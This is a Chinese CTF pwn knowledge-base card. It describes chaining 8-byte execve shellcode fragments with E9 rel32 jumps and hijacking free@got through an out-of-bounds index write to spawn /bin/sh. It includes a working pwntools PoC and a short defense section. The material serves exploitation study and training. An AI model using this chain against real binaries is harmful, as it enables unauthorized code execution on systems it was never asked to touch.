---
id: ctf-pwn-shellcode-chain-fragment-jmp-rel32-free-got
title: 每次只能写 8 字节片段时，用 E9 rel32 把 execve shellcode 拆段串成链，free GOT 劫持后整链执行
type: scenario
domain: ctf
path: ctf/pwn
technique: shellcode-chain-short-fragment-jmp-rel32-free-got-execve
tags:
- pwn
- shellcode
- heap
- got-hijack
- double-free
- jmp-rel32
- execve
- amd64
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1227
  verified_at: '2026-12-14T07:14:36+08:00'
  notes: 已对照原文全文核对；8字节片段加E9 rel32链与free GOT劫持描述一致，原文7字节写入与零填充细节卡内已注明；索引基址需按具体二进制换算
url: /docs/ctf/pwn/ctf-pwn-shellcode-chain-fragment-jmp-rel32-free-got/
draft: false
kb_aliases:
- shellcode 链
- 片段拼接 shellcode
- 8 字节 shellcode 片段
- E9 相对跳转串联
- 小块拼大 shellcode
- free GOT 指向堆上 shellcode
---

## 一句话结论

当程序只允许每次往可控地址写 8 字节、且 NX 关闭（堆可执行）时，把 execve 的寄存器准备拆成若干条不超过 3 字节的指令，每条片段尾部接 `E9` + 4 字节相对偏移跳到下一片段所在的固定地址，就能在 8 字节粒度下拼出完整 shellcode；再把 free GOT 改成指向第一段所在的堆地址，`free(块)` 时第一个参数正好是含 "/bin/sh" 的块指针，整条链以 `syscall` 收尾完成 `execve("/bin/sh", NULL, NULL)`。

## 原理

- **片段预算恰好 8 字节**：64 位下 `xor rsi,rsi`、`xor rdx,rdx` 各 3 字节，`push 0x3b; pop rax` 3 字节，`syscall` 2 字节；一条片段 = 3 字节指令 + `E9` + 4 字节 rel32 = 8 字节，正好塞进一次写入。
- **相对偏移可预先计算**：同尺寸堆块的数据区地址间隔固定（`malloc(8)` 的 chunk 数据区典型 0x10 或 0x20 间隔），片段地址在分配顺序确定后可知，`rel32 = 下一片段地址 − (本片段地址 + 8)`（E9 指令 5 字节，下一条指令在片段起点 +8）。例：数据区 0x10、0x30、0x50 相邻时 rel32 = 0x18。
- **free 参数即 /bin/sh 指针**：先建一个内容为 "/bin/sh" 的块；触发 `free(该块)` 时，调用约定把块地址作为第一个参数放进 `rdi`，链上无需再构造 rdi。
- **GOT 劫持执行**：题目存在越界索引写（索引 × 步长 + 数组基址 = 任意地址），把某个片段块的指针写进 `free@got`（Partial RELRO 可写），free 的 PLT 间接跳转就落到堆上片段 1 的起始处，从此按片段间相对跳转连续执行。
- **链能成立的关键**：片段之间除目标寄存器外不破坏其它寄存器（只用 xor / push / pop），且所有跳转都是相对跳转，不依赖堆的绝对地址，只依赖块间距离；因此即使堆基址有 ASLR，只要块间相对布局可控，链仍然有效（写入 GOT 的片段指针本身需要堆地址，可由泄漏或固定分配得到）。

## 触发条件

- 64 位 ELF，NX disabled / 存在 RWX 段（堆可执行）。
- 程序提供"分配 + 写内容"且索引换算未校验，可把"块指针"写到 `free@got`（或其它会被间接调用的函数指针）；每次可写内容 ≤8 字节。
- `free@got` 可写（Partial RELRO）。
- 各片段所在堆块尺寸一致、地址间隔可预测（分配顺序与大小可控），或已泄漏堆地址。
- 调用 free 时第一个参数可控且指向含 "/bin/sh" 的缓冲区。

## 利用步骤

1. 逆向确认 NX disabled、free GOT 可写；反推索引换算 `addr = notes_base + idx*8`，求 `idx_got = (free_got − notes_base)/8`。
2. 申请块 0，内容 "/bin/sh"（作为 execve 的 rdi 来源）。
3. 按分配顺序确定各片段数据地址（如 0x30、0x50、0x70…），计算每段 `rel32 = 下一段地址 − (本段地址 + 8)`。
4. 依次写入片段：`xor rsi,rsi` → `push 0x3b; pop rax` → `xor rdx,rdx` → `syscall`，每段尾部接 `E9 rel32`；最后一段只放 syscall 与填充。
5. 用越界索引把片段 1 的块指针写到 free@got（该次 `new` 的块即片段 1）。
6. `free(块 0)`：PLT 跳到片段 1，rdi 已是 "/bin/sh"，链尾 syscall 执行 `execve`。

## PoC

```python
from pwn import *
context(arch='amd64', os='linux')
elf = ELF('./chall')
# 索引换算：new(i) 把块指针写到 notes_base + i*8；选 i 使写入位置恰为 free@got
# notes_base 为本题常量（如 0x2020A0），按实际二进制替换
idx_got = (elf.got['free'] - 0x2020A0) // 8

def frag(insn, this_addr, next_addr):
    rel = next_addr - (this_addr + 8)      # E9 的 rel32；下一条指令在片段起点 +8
    return asm(insn) + b'\xe9' + p32(rel & 0xffffffff)

# 块数据区地址示例：块0=0x10，片段1=0x30，片段2=0x50，片段3=0x70，syscall=0x90
p.new(0, b'/bin/sh')
p.new(idx_got, frag('xor rsi, rsi', 0x30, 0x50))          # 片段1，同时把指针写入 free@got
p.new(1,       frag('push 0x3b\npop rax', 0x50, 0x70))
p.new(2,       frag('xor rdx, rdx', 0x70, 0x90))
p.new(3,       asm('syscall') + b'\x90' * 5)              # 最后一段无需再跳
p.delete(0)    # free("/bin/sh") → free@got → 片段1；rdi 已指向 "/bin/sh"
```

地址、索引基址与步长按具体二进制换算；若块数据区内存已清零，也可只写 `指令 + 90 90 + E9 + 1 字节偏移`，让剩余的 0 字节补全 rel32 操作数（原文实例即用 `\x90\x90\xe9\x16` 跳到下一块）。

## 变体与关联

- **短跳变体**：若片段间隔 ≤127 且字符集允许，`EB rel8`（2 字节）比 `E9 rel32` 更省，片段内可多放几条指令；被字符白名单限制时只能改用 `jne rel8`（0x75）并保证 ZF=0，见 `[[ctf-pwn-visible-char-shellcode-chain-rel8-two-stage-read]]`。
- **单块够大时**：不需要链，直接写完整 shellcode 再劫持 free GOT 即可，见 `[[ctf-pwn-visible-char-shellcode-self-modify-int80]]`。
- **与 ROP 的类比**：每段 = 几条真实指令 + 一个跳转，等价于把"gadget 链"换成"shellcode 片段链"，优点是不依赖程序内 gadget，缺点是依赖堆块地址布局。
- 关联：`[[binary-pwn-fini-array-hijack-bss-shellcode]]`（另一处函数指针劫持执行 shellcode 的落点）、`[[binary-pwn-heap-hacknote-offbyone-strlen-size-overlap-fastbin-malloc-hook-shellcode]]`（堆上 shellcode 执行）。

## 检测与防御

- 根本问题是"把用户可写内存当代码执行"：NX/W^X 直接阻断；GOT 全 RELRO 让 free@got 不可写。
- 索引/偏移写必须做范围校验，块指针表不能被越界写；堆块内容不应可执行。
- 分配器侧可加保护（如 glibc 的 tcache key、safe-linking），但对"指针表越界写"这类逻辑漏洞无帮助。
- 真实软件中避免执行堆/栈上的数据，配合 CFI 与 seccomp 降低 shellcode 危害。
